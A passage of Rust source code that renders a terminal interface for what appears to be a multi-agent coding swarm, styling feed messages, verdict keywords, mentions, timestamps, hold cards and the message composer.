            spans.push(Span::styled("• ", Style::default().fg(Color::Cyan)));
            rest = after;
        } else if let Some((num, after)) = trimmed.split_once(". ") {
            if !num.is_empty() && num.len() <= 3 && num.chars().all(|c| c.is_ascii_digit()) {
                if leading_spaces > 0 {
                    spans.push(Span::raw(" ".repeat(leading_spaces.min(6))));
                }
                spans.push(Span::styled(format!("{num}. "), Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)));
                rest = after;
            }
        }

        // Highlight structured leading labels
        for label in [
            "Status:",
            "Blocker:",
            "Question:",
            "Diff:",
            "Changes:",
            "Review:",
            "Verdict:",
            "Next:",
            "Result:",
            "Tested by builder:",
            "Waiting on you:",
            "Item:",
        ] {
            if let Some(after) = rest.strip_prefix(label) {
                let col = match label {
                    "Blocker:" => Color::Red,
                    "Question:" | "Waiting on you:" => Color::Yellow,
                    _ => Color::Magenta,
                };
                spans.push(Span::styled(label.to_string(), Style::default().fg(col).add_modifier(Modifier::BOLD)));
                rest = after;
                break;
            }
        }

        push_inline_spans(&mut spans, rest, &mut remaining);
        out.push(Line::from(spans));
    }
    if !remaining.is_empty() {
        // A code block or diff should still start on its own line.
        if out.is_empty() || ["```", "diff --git ", "--- a/", "@@ "].iter().any(|start| body.trim_start().starts_with(start)) {
            out.insert(0, Line::default());
        }
        out[0].spans.splice(0..0, recipient_prefix(remaining));
    }
    out
}

fn push_inline_spans(out: &mut Vec<Span<'static>>, text: &str, remaining: &mut Vec<&str>) {
    let mut i = 0;
    let bytes = text.as_bytes();
    let mut plain_start = 0;

    while i < bytes.len() {
        // Inline `code`
        if bytes[i] == b'`' {
            if let Some(end_rel) = text[i + 1..].find('`') {
                if i > plain_start {
                    push_token_spans(out, &text[plain_start..i], remaining);
                }
                let code = &text[i + 1..i + 1 + end_rel];
                let shown = if is_hex64(code) { &code[..8] } else { code };
                out.push(Span::styled(shown.to_string(), Style::default().fg(Color::Cyan)));
                i = i + 1 + end_rel + 1;
                plain_start = i;
                continue;
            }
        }
        // Inline **bold**
        if bytes[i] == b'*' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            if let Some(end_rel) = text[i + 2..].find("**") {
                if i > plain_start {
                    push_token_spans(out, &text[plain_start..i], remaining);
                }
                let bold = &text[i + 2..i + 2 + end_rel];
                out.push(Span::styled(bold.to_string(), Style::default().fg(Color::White).add_modifier(Modifier::BOLD)));
                i = i + 2 + end_rel + 2;
                plain_start = i;
                continue;
            }
        }
        i += 1;
    }
    if plain_start < text.len() {
        push_token_spans(out, &text[plain_start..], remaining);
    }
}

/// Match prose only at the current token. Searching the entire remaining message for
/// every verdict used to rescan long lists and split flags like --no-fail-fast.
fn keyword_at(text: &str) -> Option<Span<'static>> {
    // Ordered so multi-word phrases and negations win over single-word stems at the same offset.
    const PHRASES: &[(&str, Color, bool)] = &[
        ("not approved", Color::Red, true),
        ("not admitted", Color::Red, true),
        ("not verified", Color::Yellow, false),
        ("not resolved", Color::Yellow, false),
        ("not passed", Color::Yellow, false),
        ("review blocked", Color::Red, true),
        ("known limit", Color::Yellow, false),
        ("do:configure", Color::Yellow, true),
        ("do:pr_open", Color::Yellow, true),
        ("do:apply", Color::Yellow, true),
        ("approving", Color::Green, true),
        ("approved", Color::Green, true),
        ("approve", Color::Green, true),
        ("admitted", Color::Green, false),
        ("admit", Color::Green, false),
        ("verified", Color::Green, false),
        ("resolved", Color::Green, false),
        ("passed", Color::Green, false),
        ("objections", Color::Red, true),
        ("objection", Color::Red, true),
        ("objected", Color::Red, true),
        ("disputed", Color::Red, true),
        ("dispute", Color::Red, true),
        ("rejected", Color::Red, true),
        ("reject", Color::Red, true),
        ("refused", Color::Red, true),
        ("refuse", Color::Red, true),
        ("failing", Color::Red, true),
        ("failed", Color::Red, true),
        ("fail", Color::Red, true),
        ("unreviewed", Color::Yellow, true),
        ("blocked", Color::Yellow, true),
        ("pending", Color::Yellow, false),
        ("tainted", Color::Yellow, false),
        ("caveat", Color::Yellow, false),
        ("http 401", Color::Red, true),
    ];

    for &(kw, color, bold) in PHRASES {
        if !text.get(..kw.len()).is_some_and(|prefix| prefix.eq_ignore_ascii_case(kw)) {
            continue;
        }
        let tail = &text[kw.len()..];
        // A final period is punctuation, but a dot inside a filename isn't.
        let tail = tail.strip_prefix('.').unwrap_or(tail);
        if tail.starts_with(|c: char| !c.is_whitespace() && !",;:!?)]}\"'".contains(c)) {
            continue;
        }
        let mut style = Style::default().fg(color);
        if bold {
            style = style.add_modifier(Modifier::BOLD);
        }
        return Some(Span::styled(text[..kw.len()].to_string(), style));
    }
    None
}

/// Highlight `#spaces`, `@mentions` (compacting `@<64-hex>` to `@<8-hex>`), file paths
/// (`a/b.rs:12`), and compact standalone 64-hex ids to dimmed 8-hex.
fn push_token_spans(out: &mut Vec<Span<'static>>, text: &str, remaining: &mut Vec<&str>) {
    let bytes = text.as_bytes();
    let mut i = 0;
    let mut plain_start = 0;

    while i < bytes.len() {
        let boundary = i == 0 || matches!(bytes[i - 1], b' ' | b'\t' | b'(' | b'[' | b',' | b':' | b'"' | b'\'');
        if boundary && (bytes[i] == b'#' || bytes[i] == b'@') && i + 1 < bytes.len() && bytes[i + 1].is_ascii_alphanumeric() {
            let mut j = i + 1;
            while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || matches!(bytes[j], b'-' | b'_')) {
                j += 1;
            }
            let inner = &text[i + 1..j];
            // Avoid matching bare numbers like `#12` unless it's a 64-hex mention (`@<64-hex>`)
            let is_hex_mention = bytes[i] == b'@' && is_hex64(inner);
            if is_hex_mention || bytes[i + 1].is_ascii_alphabetic() {
                if i > plain_start {
                    out.push(Span::raw(text[plain_start..i].to_string()));
                }
                let target = remaining.iter().position(|name| bytes[i] == b'@' && split_name_key(name).0 == inner);
                if let Some(index) = target {
                    push_recipient(out, remaining.remove(index));
                } else if is_hex_mention {
                    out.push(Span::styled(format!("@{}", &inner[..8]), Style::default().fg(Color::DarkGray)));
                } else {
                    let col = if bytes[i] == b'#' { Color::Cyan } else { Color::LightMagenta };
                    out.push(Span::styled(text[i..j].to_string(), Style::default().fg(col)));
                }
                i = j;
                plain_start = j;
                continue;
            }
        }
        // Keep an option together, including hyphens inside its name.
        if boundary && text[i..].starts_with("--") && bytes.get(i + 2).is_some_and(u8::is_ascii_alphabetic) {
            let mut j = i + 2;
            while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || matches!(bytes[j], b'-' | b'_')) {
                j += 1;
            }
            if i > plain_start {
                out.push(Span::raw(text[plain_start..i].to_string()));
            }
            out.push(Span::styled(text[i..j].to_string(), Style::default().fg(Color::Cyan)));
            i = j;
            plain_start = j;
            continue;
        }
        // Standalone 64-hex hash -> compact dimmed 8-hex
        if boundary && matches!(bytes[i], b'0'..=b'9' | b'a'..=b'f') {
            let mut j = i;
            while j < bytes.len() && matches!(bytes[j], b'0'..=b'9' | b'a'..=b'f') {
                j += 1;
            }
            let end_ok = j == bytes.len() || !bytes[j].is_ascii_alphanumeric();
            if j - i == 64 && end_ok {
                if i > plain_start {
                    out.push(Span::raw(text[plain_start..i].to_string()));
                }
                out.push(Span::styled(text[i..i + 8].to_string(), Style::default().fg(Color::DarkGray)));
                i = j;
                plain_start = j;
                continue;
            }
        }
        // File path with slash and extension (e.g. `ekip/src/tui.rs:42`)
        if boundary && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'.') {
            let mut j = i;
            let mut has_slash = false;
            let mut has_dot = false;
            while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || matches!(bytes[j], b'/' | b'.' | b'_' | b'-' | b':')) {
                if bytes[j] == b'/' {
                    has_slash = true;
                } else if bytes[j] == b'.' && j > i {
                    has_dot = true;
                }
                j += 1;
            }
            while j > i && matches!(bytes[j - 1], b'.' | b':') {
                j -= 1;
            }
            let tok = &text[i..j];
            if has_slash && has_dot && !tok.contains("://") && tok.len() >= 5 {
                if i > plain_start {
                    out.push(Span::raw(text[plain_start..i].to_string()));
                }
                out.push(Span::styled(tok.to_string(), Style::default().fg(Color::LightBlue)));
                i = j;
                plain_start = j;
                continue;
            }
        }
        if boundary && bytes[i].is_ascii_alphabetic() {
            if let Some(span) = keyword_at(&text[i..]) {
                if i > plain_start {
                    out.push(Span::raw(text[plain_start..i].to_string()));
                }
                i += span.content.len();
                out.push(span);
                plain_start = i;
                continue;
            }
        }
        i += text[i..].chars().next().map_or(1, char::len_utf8);
    }

    if plain_start < text.len() {
        out.push(Span::raw(text[plain_start..].to_string()));
    }
}

/// Seconds east of UTC that local time stood at, at `at_ms` (milliseconds since the epoch): the
/// one place the cockpit asks the system for its time zone. UTC where it cannot tell.
fn local_offset_s(at_ms: u64) -> i64 {
    #[cfg(unix)]
    {
        let t = (at_ms / 1000) as libc::time_t;
        // SAFETY: `tm` is plain data that `localtime_r` fills; both pointers live for the call.
        let mut tm: libc::tm = unsafe { std::mem::zeroed() };
        if !unsafe { libc::localtime_r(&t, &mut tm) }.is_null() {
            return tm.tm_gmtoff as i64;
        }
    }
    #[cfg(not(unix))]
    let _ = at_ms;
    0
}

/// When something happened, as the feed shows it: `HH:MM` on the day it is now, with a short
/// date before it on an earlier day (`7 Dec 14:02`), and the year too in an earlier year. Each
/// time is taken with its own offset from UTC, in seconds.
fn stamp_text(at_ms: u64, at_offset_s: i64, now_ms: u64, now_offset_s: i64) -> String {
    const MONTHS: [&str; 12] = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
    let local_at = (at_ms / 1000) as i64 + at_offset_s;
    let local_now = (now_ms / 1000) as i64 + now_offset_s;
    let (day_at, day_now) = (local_at.div_euclid(86_400), local_now.div_euclid(86_400));
    let secs = local_at.rem_euclid(86_400);
    let hm = format!("{:02}:{:02}", secs / 3600, secs % 3600 / 60);
    if day_at >= day_now {
        return hm;
    }
    let (year, month, day) = civil_of_days(day_at);
    if year == civil_of_days(day_now).0 {
        format!("{day} {} {hm}", MONTHS[month as usize - 1])
    } else {
        format!("{day} {} {year} {hm}", MONTHS[month as usize - 1])
    }
}

/// The calendar date (year, month 1..=12, day) of a count of days since 1970-01-01
/// (H. Hinnant's `civil_from_days`).
fn civil_of_days(days: i64) -> (i64, u32, u32) {
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let month = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    let year = yoe + era * 400 + i64::from(month <= 2);
    (year, month, day)
}

/// The local time of a feed item as drawn beside it, or nothing when it has no time.
fn feed_stamp(at: Option<u64>, now_ms: u64, now_offset_s: i64) -> String {
    at.map(|at| stamp_text(at, local_offset_s(at), now_ms, now_offset_s)).unwrap_or_default()
}

/// A one-line notice with its time at the right edge of `width` columns. A notice too long for
/// one row is wrapped short of the time's column, so the time keeps its place on the first row.
fn with_stamp_right(spans: Vec<Span<'static>>, stamp: &str, width: usize) -> Vec<Line<'static>> {
    let line = Line::from(spans);
    let stamp_w = stamp.chars().count();
    if stamp.is_empty() || width < stamp_w + 12 {
        return vec![line];
    }
    let mut rows = if line.width() + 1 + stamp_w <= width { vec![line] } else { wrap_styled_line(line, width - stamp_w - 1) };
    let first = &mut rows[0];
    let pad = width - stamp_w - first.width();
    first.spans.push(Span::raw(" ".repeat(pad)));
    first.spans.push(Span::styled(stamp.to_string(), Style::default().fg(Color::DarkGray)));
    rows
}

/// U3: wrap a styled `Line` to at most `max_w` display columns so a rail can be prepended to
/// every single output row (an unbreakable agent line can never escape its rail at column 0).
fn wrap_styled_line(mut line: Line<'static>, max_w: usize) -> Vec<Line<'static>> {
    let max_w = max_w.max(1);
    for span in &mut line.spans {
        if span.content.contains('\t') {
            span.content = span.content.replace('\t', "    ").into();
        }
    }
    if line.width() <= max_w {
        return vec![line];
    }

    // A word can cross spans (e.g. inline code followed by punctuation). Track the
    // last separator that fits, falling back to graphemes for oversized tokens.
    let glyphs: Vec<_> = line.styled_graphemes(Style::default()).collect();
    let mut rows = Vec::new();
    let mut start = 0;
    while start < glyphs.len() {
        let mut width = 0;
        let mut end = start;
        let mut last_space = None;
        let mut has_word = false;
        while end < glyphs.len() {
            let symbol = glyphs[end].symbol;
            let space = symbol == " ";
            if space && has_word {
                last_space = Some(end);
            }
            width += Span::raw(symbol).width();
            if width > max_w && end > start {
                break;
            }
            has_word |= !space;
            end += 1;
        }
        let mut next = end;
        if end < glyphs.len() {
            if let Some(space) = last_space {
                end = space;
                next = space + 1;
            }
        }
        let mut spans: Vec<Span<'static>> = Vec::new();
        for glyph in &glyphs[start..end] {
            if let Some(last) = spans.last_mut().filter(|s| s.style == glyph.style) {
                last.content.to_mut().push_str(glyph.symbol);
            } else {
                spans.push(Span::styled(glyph.symbol.to_string(), glyph.style));
            }
        }
        rows.push(Line::from(spans));
        start = next;
    }
    rows
}

/// Only a tagged recipient gets the two-color treatment and short identity.
/// An existing @word in prose consumes its tag. Add any others before the text.
fn push_recipient(out: &mut Vec<Span<'static>>, name: &str) {
    let (label, key) = split_name_key(name);
    out.push(Span::styled(format!("@{label}"), Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)));
    if let Some(id) = key {
        out.push(Span::styled(format!(" {id}"), Style::default().fg(Color::DarkGray)));
    }
}

fn recipient_prefix(names: Vec<&str>) -> Vec<Span<'static>> {
    let mut prefix = Vec::new();
    for name in names {
        push_recipient(&mut prefix, name);
        prefix.push(Span::raw("  "));
    }
    prefix
}

/// Wrap before adding the rail so every row, including long agent text, stays inside it.
fn rail_body_lines(body: &str, rail_col: Color, body_w: usize, recipients: &[String]) -> Vec<Line<'static>> {
    let lines = styled_body_lines(body, "", recipients);
    let tagged = !recipients.is_empty();
    let mut out = Vec::new();
    for line in lines {
        for mut wrapped in wrap_styled_line(line, body_w.saturating_sub(usize::from(tagged))) {
            let rail = if tagged && out.is_empty() {
                Span::styled("├→ ", Style::default().fg(Color::Cyan))
            } else {
                Span::styled(if tagged { "│  " } else { "│ " }, Style::default().fg(rail_col))
            };
            wrapped.spans.insert(0, rail);
            out.push(wrapped);
        }
    }
    out
}

fn mention_color(wake: &str) -> Color {
    match wake {
        "yes" => Color::Green,
        "no" | "unknown" => Color::Yellow,
        "not yet" | "counts" => Color::Cyan,
        _ => Color::DarkGray,
    }
}

fn mention_card_lines(mentions: &[MentionNote], rail_col: Color, body_w: usize) -> Vec<Line<'static>> {
    let mut spans = vec![Span::styled("→ ", Style::default().fg(Color::DarkGray))];
    for (i, m) in mentions.iter().filter(|m| !matches!(m.wake, "yes" | "person")).enumerate() {
        if i > 0 {
            spans.push(Span::styled(" · ", Style::default().fg(Color::DarkGray)));
        }
        spans.push(Span::styled(m.name.clone(), Style::default().fg(Color::Gray)));
        spans.push(Span::styled(": ", Style::default().fg(Color::DarkGray)));
        spans.push(Span::styled(m.label(), Style::default().fg(mention_color(m.wake))));
    }
    if spans.len() == 1 { return Vec::new(); }
    wrap_styled_line(Line::from(spans), body_w)
        .into_iter()
        .map(|mut wrapped| {
            wrapped.spans.insert(0, Span::styled("│ ", Style::default().fg(rail_col)));
            wrapped
        })
        .collect()
}

fn draw_main_pane(f: &mut Frame, area: Rect, app: &mut App, show_space_pills: bool) {
    // the composer grows with its text, up to COMPOSER_MAX_ROWS and a third of the screen, and
    // wraps one column short of its edge so the cursor has a place after a full row
    let composer_inner = area.width.saturating_sub(2) as usize;
    app.composer_w = composer_inner.saturating_sub(1).max(1);
    let rows = composer_rows(&app.input, app.composer_w);
    let cap = COMPOSER_MAX_ROWS.min((f.area().height / 3).saturating_sub(2) as usize).max(1);
    let shown_rows = rows.len().clamp(1, cap);
    let chunks = Layout::default()
        .direction(Direction::Vertical)
        .constraints([Constraint::Min(4), Constraint::Length(1), Constraint::Length(shown_rows as u16 + 2)])
        .split(area);

    // Top border title: either clickable space pills (narrow) or crisp active space title (wide/medium)
    let mut title_spans = vec![Span::raw(" ")];
    if show_space_pills {
        let mut x_cursor = chunks[0].x + 2;
        for (i, s) in app.snap.spaces.iter().enumerate() {
            if i > 0 {
                title_spans.push(Span::styled(" · ", Style::default().fg(Color::DarkGray)));
                x_cursor = x_cursor.saturating_add(3);
            }
            let is_active = s.name == app.active_space;
            let label = format!("#{}", s.name);
            let w = label.chars().count() as u16;
            app.hits.top_spaces.push((Rect { x: x_cursor, y: chunks[0].y, width: w, height: 1 }, s.name.clone()));
            x_cursor = x_cursor.saturating_add(w);
            if is_active {
                title_spans.push(Span::styled(label, Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)));
            } else {
                title_spans.push(Span::styled(label, Style::default().fg(Color::Gray)));
            }
        }
    } else {
        title_spans.push(Span::styled(format!("#{}", app.active_space), Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)));
        if let Some(s) = app.snap.spaces.iter().find(|s| s.name == app.active_space) {
            if !s.badge.is_empty() {
                let col = if s.badge == "gated" { Color::Green } else { Color::Yellow };
                title_spans.push(Span::styled(format!(" [{}]", s.badge), Style::default().fg(col)));
            }
            title_spans.push(Span::styled(format!(" · {}", s.count), Style::default().fg(Color::DarkGray)));
        }
    }
    if app.scroll_up > 0 {
        title_spans.push(Span::styled(" [PgDn ↓]", Style::default().fg(Color::Cyan)));
    }
    title_spans.push(Span::raw(" "));

    // T1: a hold drawn whole, in place of the feed, while it waits
    if let Some(pane) = app.pane.as_ref() {
        if !app.snap.holds.iter().any(|h| h.hold == pane.hold) {
            app.pane = None;
            app.flash("That hold is no longer waiting");
        }
    }
    if app.pane.is_some() {
        draw_hold_pane(f, chunks[0], app);
    }
    let inner_w = chunks[0].width.saturating_sub(2).max(1) as usize;
    let body_w = inner_w.saturating_sub(2).max(1);
    let card_w = chunks[0].width.saturating_sub(4).max(16) as usize;
    // the time of each item, at the right edge of the cards
    let now_ms = kernel::kernel::wall_clock();
    let now_offset = local_offset_s(now_ms);
    let card_top = |title_spans: Vec<Span<'static>>, rail_col: Color, stamp: &str| -> Line<'static> {
        let used: usize = title_spans.iter().map(|s| s.width()).sum();
        let stamp_w = if stamp.is_empty() { 0 } else { stamp.chars().count() + 1 };
        let fill = card_w.saturating_sub(used + 3 + stamp_w);
        let mut out = vec![Span::styled("╭─ ", Style::default().fg(rail_col))];
        out.extend(title_spans);
        if fill > 1 {
            out.push(Span::styled(format!(" {}", "─".repeat(fill - 1)), Style::default().fg(Color::DarkGray)));
        }
        if !stamp.is_empty() {
            out.push(Span::styled(format!(" {stamp}"), Style::default().fg(Color::DarkGray)));
        }
        Line::from(out)
    };
    let card_bottom = |rail_col: Color| -> Line<'static> {
        Line::from(vec![
            Span::styled("╰", Style::default().fg(rail_col)),
            Span::styled("─".repeat(card_w.min(24)), Style::default().fg(Color::DarkGray)),
        ])
    };

    let message = |lines: &mut Vec<Line<'static>>, hdr, item: &FeedItem, col, rail, stamp: &str| {
        let tagged = !item.recipients.is_empty();
        let top = if tagged { Color::LightMagenta } else { col };
        lines.push(card_top(hdr, top, stamp));
        let mut rows = rail_body_lines(&item.body, rail, body_w, &item.recipients);
        let feedback = mention_card_lines(&item.mentions, rail, body_w);
        if tagged && rows.len() == 1 && feedback.is_empty() {
            rows[0].spans[0].content = "╰→ ".into();
            lines.extend(rows);
        } else {
            lines.extend(rows);
            lines.extend(feedback);
            lines.push(card_bottom(rail));
        }
        lines.push(Line::default());
    };
    let mut lines: Vec<Line> = Vec::new();
    for item in app.current_feed().iter().filter(|_| app.pane.is_none()) {
        let stamp = feed_stamp(item.at, now_ms, now_offset);
        match item.kind {
            FeedKind::Person => {
                let mut hdr = vec![Span::styled("you", Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD))];
                if !item.meta.is_empty() {
                    hdr.push(Span::styled(format!(" · {}", item.meta), Style::default().fg(Color::DarkGray)));
                }
                message(&mut lines, hdr, item, Color::Cyan, Color::Cyan, &stamp);
            }
            FeedKind::Agent => {
                let author_col = if item.orchestrator || !item.recipients.is_empty() {
                    Color::LightMagenta
                } else if item.author.starts_with("gardener") || item.author.starts_with("tidy") {
                    Color::Yellow
                } else if item.author.starts_with("review") {
                    Color::LightBlue
                } else if item.author.starts_with("build") {
                    Color::LightGreen
                } else {
                    Color::White
                };
                let (name_part, key_part) = split_name_key(&item.author);
                let mut hdr = vec![Span::styled(name_part.to_string(), Style::default().fg(author_col).add_modifier(Modifier::BOLD))];
                if let Some(key8) = key_part {
                    hdr.push(Span::styled(format!(" {key8}"), Style::default().fg(Color::DarkGray)));
                }
                if !item.meta.is_empty() {
                    let meta_col = if item.meta.contains("tainted") {
                        Color::Yellow
                    } else if item.meta.contains("admitted") {
                        Color::Green
                    } else {
                        Color::Gray
                    };
                    hdr.push(Span::styled(format!("  [{}]", item.meta), Style::default().fg(meta_col)));
                }
                message(&mut lines, hdr, item, author_col, Color::DarkGray, &stamp);
            }
            FeedKind::Milestone => {
                let (name_part, key_part) = split_name_key(&item.author);
                let mut spans = vec![
                    Span::styled("  · ", Style::default().fg(Color::DarkGray)),
                    Span::styled(name_part.to_string(), Style::default().fg(Color::Gray)),
                ];
                if let Some(key8) = key_part {
                    spans.push(Span::styled(format!(" {key8}"), Style::default().fg(Color::DarkGray)));
                }
                spans.push(Span::styled(": ", Style::default().fg(Color::DarkGray)));
                // T3: a tainted line says so
                if !item.meta.is_empty() {
                    spans.push(Span::styled(format!("[{}] ", item.meta), Style::default().fg(Color::Yellow)));
                }
                let mut remaining: Vec<_> = item.recipients.iter().map(String::as_str).collect();
                let mut body = Vec::new();
                push_inline_spans(&mut body, &item.body, &mut remaining);
                spans.extend(recipient_prefix(remaining));
                spans.extend(body);
                lines.extend(with_stamp_right(spans, &stamp, card_w.min(inner_w)));
                let blocked: Vec<MentionNote> = item.mentions.iter().filter(|m| !matches!(m.wake, "yes" | "person")).cloned().collect();
                if !blocked.is_empty() {
                    let mut mspans = vec![Span::styled("→ ", Style::default().fg(Color::DarkGray))];
                    for (i, m) in blocked.iter().enumerate() {
                        if i > 0 {
                            mspans.push(Span::styled(" · ", Style::default().fg(Color::DarkGray)));
                        }
                        mspans.push(Span::styled(m.name.clone(), Style::default().fg(Color::Gray)));
                        mspans.push(Span::styled(": ", Style::default().fg(Color::DarkGray)));
                        mspans.push(Span::styled(m.label(), Style::default().fg(mention_color(m.wake))));
                    }
                    for mut wrapped in wrap_styled_line(Line::from(mspans), inner_w.saturating_sub(4).max(1)) {
                        wrapped.spans.insert(0, Span::raw("    "));
                        lines.push(wrapped);
                    }
                }
            }
            FeedKind::Hold => {
                let hdr = vec![Span::styled(
                    format!("▲ {}", item.author),
                    Style::default().fg(Color::Yellow).add_modifier(Modifier::BOLD),
                )];
                lines.push(card_top(hdr, Color::Yellow, &stamp));
                let mut body_spans = vec![Span::styled("│ ", Style::default().fg(Color::Yellow))];
                body_spans.extend(styled_compact_hashes(&item.body, Style::default().fg(Color::Yellow)));
                lines.push(Line::from(body_spans));
                lines.push(card_bottom(Color::Yellow));
                lines.push(Line::from(""));
            }
            FeedKind::Node { alert } => {
                // the node's voice: never the hold's ▲ and yellow
                let (mark, col) = if alert { ("! ", Color::LightRed) } else { ("· ", Color::Gray) };
                let mut spans = vec![
                    Span::styled(mark, Style::default().fg(col).add_modifier(Modifier::BOLD)),
                    Span::styled("node: ", Style::default().fg(col).add_modifier(Modifier::BOLD)),
                ];
                spans.extend(styled_compact_hashes(&item.body, Style::default().fg(col)));
                lines.extend(with_stamp_right(spans, &stamp, card_w.min(inner_w)));
                // what a body or a check wrote: quoted, dim, no highlighting, cut short
                if let Some(q) = &item.quoted {
                    lines.push(Line::from(Span::styled("  ┆ it wrote:", Style::default().fg(Color::DarkGray).add_modifier(Modifier::ITALIC))));
                    let all: Vec<&str> = q.lines().collect();
                    for l in all.iter().take(QUOTED_LINES) {
                        lines.push(Line::from(Span::styled(format!("  ┆ {l}"), Style::default().fg(Color::DarkGray).add_modifier(Modifier::ITALIC))));
                    }
                    if all.len() > QUOTED_LINES {
                        lines.push(Line::from(Span::styled(format!("  ┆ … {} more lines", all.len() - QUOTED_LINES), Style::default().fg(Color::DarkGray))));
                    }
                }
            }
            FeedKind::System => {
                let spans = vec![Span::styled("· ", Style::default().fg(Color::Cyan)), Span::styled(item.body.clone(), Style::default().fg(Color::Gray))];
                lines.extend(with_stamp_right(spans, &stamp, card_w.min(inner_w)));
                lines.push(Line::from(""));
            }
        }
    }

    let inner_h = chunks[0].height.saturating_sub(2) as usize;
    let inner_w = chunks[0].width.saturating_sub(2).max(1) as usize;
    let total_wrapped: usize = lines
        .iter()
        .map(|l| {
            let w = l.width();
            if w == 0 { 1 } else { w.div_ceil(inner_w) }
        })
        .sum();
    let max_scroll = total_wrapped.saturating_sub(inner_h);
    let scroll_y = max_scroll.saturating_sub(app.scroll_up) as u16;

    let feed = Paragraph::new(lines)
        .block(
            Block::default()
                .title(Line::from(title_spans))
                .borders(Borders::ALL)
                .border_type(BorderType::Rounded)
                .border_style(Style::default().fg(Color::DarkGray)),
        )
        .wrap(Wrap { trim: false })
        .scroll((scroll_y, 0));
    if app.pane.is_none() {
        f.render_widget(feed, chunks[0]);
    }

    // 2. Transient feedback and live activity on small terminals.
    let status_line = if let Some((msg, _)) = &app.status_flash {
        Line::from(vec![
            Span::styled(" · ", Style::default().fg(Color::Cyan)),
            Span::styled(msg.clone(), Style::default().fg(Color::Cyan)),
        ])
    } else if let Some(first) = app.snap.live.first().filter(|_| f.area().width < 120) {
        let now = kernel::kernel::wall_clock();
        let secs = now.saturating_sub(first.opened_at) / 1000;
        let who = app.snap.live_names.first().map_or(first.body.as_str(), String::as_str);
        let (who_name, who_key) = split_name_key(who);
        let spin = SPINNER[app.tick % SPINNER.len()];
        let tool = first.last_tool.as_deref().filter(|_| !app.hide_tools).map(|t| format!(" · last: {t}")).unwrap_or_default();
        let more = if app.snap.live.len() > 1 { format!("  (+{} more)", app.snap.live.len() - 1) } else { String::new() };
        // U2: always draw the 8-hex key beside the label in the activity strip (key first so a long label cannot clip it).
        let mut spans = vec![Span::styled(format!(" {spin} "), Style::default().fg(Color::Green))];
        if let Some(k8) = who_key {
            spans.push(Span::styled(format!("{k8} "), Style::default().fg(Color::Gray)));
        }
        spans.push(Span::styled(who_name.to_string(), Style::default().add_modifier(Modifier::BOLD)));
        spans.push(Span::styled(format!(" · {secs}s · {}{tool}{more}", activity_count(first.tool_calls, "tool")), Style::default().fg(Color::Gray)));
        Line::from(spans)
    } else if !app.snap.holds.is_empty() {
        Line::from(vec![
            Span::styled(" ▲ ", Style::default().fg(Color::Yellow)),
            Span::styled(
                format!("{} action(s) waiting — click a hold or type /hold <id>", app.snap.holds.len()),
                Style::default().fg(Color::Yellow),
            ),
        ])
    } else if app.active_space != prompt::FIRST_SPACE {
        Line::from(Span::styled(
            format!(" Esc  Back to #{}", prompt::FIRST_SPACE),
            Style::default().fg(Color::Gray),
        ))
    } else {
        Line::default()
    };
    f.render_widget(Paragraph::new(status_line), chunks[1]);

    // A mention is visible to the readers of the space.
    let composer_title = if read_only_badge(&app.snap.spaces, &app.active_space).is_some() {
        format!(" #{} · read only ", app.active_space)
    } else {
        format!(" Message #{} ", app.active_space)
    };
    // the rows that show: from the top, or scrolled so the cursor's row is the last one shown
    let (cursor_row, cursor_col) = composer_cursor(&app.input, &rows, app.cursor_char);
    let top = (cursor_row + 1).saturating_sub(shown_rows);
    let chars: Vec<char> = app.input.chars().collect();
    let visible: Vec<Line> = rows.iter().skip(top).take(shown_rows).map(|r| Line::from(chars[r.start..r.end].iter().collect::<String>())).collect();
    let input_box = Paragraph::new(visible).block(
        Block::default()
            .title(Span::styled(composer_title, Style::default().fg(Color::Cyan)))
            .borders(Borders::ALL)
            .border_type(BorderType::Rounded)
            .border_style(Style::default().fg(Color::Cyan)),
    );
    f.render_widget(input_box, chunks[2]);

    let cursor_x = chunks[2].x + 1 + (cursor_col.min(composer_inner.saturating_sub(1)) as u16);
    let cursor_y = chunks[2].y + 1 + (cursor_row - top) as u16;
    f.set_cursor_position((cursor_x, cursor_y));
}

fn draw_nav_pane(f: &mut Frame, area: Rect, app: &mut App, bordered: bool) {
    let inner = if bordered {
        let block = Block::default()
            .title(Span::styled(" Swarm ", Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)))
            .borders(Borders::ALL)
            .border_type(BorderType::Rounded)
            .border_style(Style::default().fg(Color::DarkGray));
        let inner = block.inner(area);
        f.render_widget(block, area);
        inner
    } else {
        area
    };

    let inner = if bordered && inner.height >= 6 {
        let budget = Rect::new(inner.x, inner.bottom() - 3, inner.width, 3);
        draw_budget(f, budget, &app.snap);
        Rect { height: inner.height - 3, ..inner }
    } else { inner };
    let mut lines: Vec<Line> = Vec::new();
    let max_w = inner.width as usize;

    // 1. Spaces (primary navigation)
    lines.push(Line::from(Span::styled("SPACES", Style::default().fg(Color::Gray).add_modifier(Modifier::BOLD))));
    for s in &app.snap.spaces {
        let row_y = inner.y.saturating_add(lines.len() as u16);
        if row_y < inner.y.saturating_add(inner.height) {
            app.hits.space_rows.push((Rect { x: inner.x, y: row_y, width: inner.width, height: 1 }, s.name.clone()));
        }
        let active = s.name == app.active_space;
        let prefix = if active { "▸ " } else { "  " };
        let name_style = if active {
            Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD)
        } else {
            Style::default().fg(Color::White)
        };
        let mut spans = vec![
            Span::styled(prefix, name_style),
            Span::styled(format!("#{}", s.name), name_style),
            Span::styled(format!(" {}", s.count), Style::default().fg(Color::DarkGray)),
        ];
        if !s.badge.is_empty() {
